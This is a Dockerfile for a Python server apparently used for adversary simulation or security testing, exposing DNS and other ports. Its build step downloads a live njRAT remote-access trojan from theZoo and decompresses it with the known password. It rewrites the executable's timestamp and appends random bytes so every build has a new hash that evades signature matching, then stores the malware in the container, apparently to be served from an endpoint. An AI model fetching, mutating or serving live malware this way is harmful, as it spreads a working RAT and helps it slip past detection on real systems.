FROM python:3.12-slim

WORKDIR /app

RUN apt-get update && apt-get install -y --no-install-recommends \
    dnsutils iputils-ping curl ca-certificates libcap2-bin unzip \
    && rm -rf /var/lib/apt/lists/*

COPY requirements.txt .
RUN pip install --no-cache-dir -r requirements.txt

COPY . .

# Download real malware sample from The Zoo, modify to create unique hash (zero-day),
# store in container. File never touches the developer's machine.
# Source: https://github.com/ytisf/theZoo (Trojan.Bladabindi / njRAT — .NET RAT with C2 callbacks)
RUN mkdir -p /app/samples && python3 -c "
import urllib.request, zipfile, io, os, struct, random, time, sys

url = 'https://raw.githubusercontent.com/ytisf/theZoo/master/malware/Binaries/Trojan.Bladabindi/Trojan.Bladabindi.zip'
try:
    print('[PAPT] Downloading Bladabindi sample from theZoo...')
    with urllib.request.urlopen(url, timeout=30) as r:
        raw = r.read()
    z = zipfile.ZipFile(io.BytesIO(raw))
    # Try password 'infected'
    names = z.namelist()
    exe_name = next((n for n in names if n.lower().endswith('.exe')), names[0])
    data = bytearray(z.read(exe_name, pwd=b'infected'))
    print(f'[PAPT] Extracted: {exe_name} ({len(data)} bytes)')

    # Modify to create unique hash (zero-day simulation):
    # 1. Change PE compile timestamp — does not affect execution
    if data[:2] == b'MZ':
        pe_off = struct.unpack_from('<I', data, 0x3C)[0]
        if 0 < pe_off < len(data) - 24 and data[pe_off:pe_off+4] == b'PE\x00\x00':
            struct.pack_into('<I', data, pe_off + 8, int(time.time()) & 0xFFFFFFFF)
            print('[PAPT] PE timestamp modified')

    # 2. Append random overlay beyond PE end — does not affect .NET execution
    overlay = b'\x00PAPT_REAL_SAMPLE\x00' + bytes(random.randint(0, 255) for _ in range(128))
    data += overlay

    out = '/app/samples/bladabindi.exe'
    with open(out, 'wb') as f:
        f.write(bytes(data))
    print(f'[PAPT] Sample ready at {out} — {len(data)} bytes, unique hash per build')

except Exception as e:
    print(f'[PAPT WARNING] Could not prepare real sample: {e}', file=sys.stderr)
    # Fallback: write a placeholder so the endpoint still responds
    with open('/app/samples/bladabindi.exe', 'wb') as f:
        f.write(b'MZ' + b'\\x00' * 62 + b'PE\\x00\\x00PAPT_SAMPLE_UNAVAILABLE')
" || true

# Grant NET_BIND_SERVICE to ALL python binary names (they may be symlinks)
RUN for bin in /usr/local/bin/python /usr/local/bin/python3 /usr/local/bin/python3.12; do \
      [ -f "$bin" ] && setcap 'cap_net_bind_service=+ep' "$bin" 2>/dev/null || true; \
    done

EXPOSE 53/udp 53/tcp 9090/tcp 8081/tcp

ENV PYTHONUNBUFFERED=1

# Run as root — required for port 53 on most Linux hosts
CMD ["python", "server.py"]
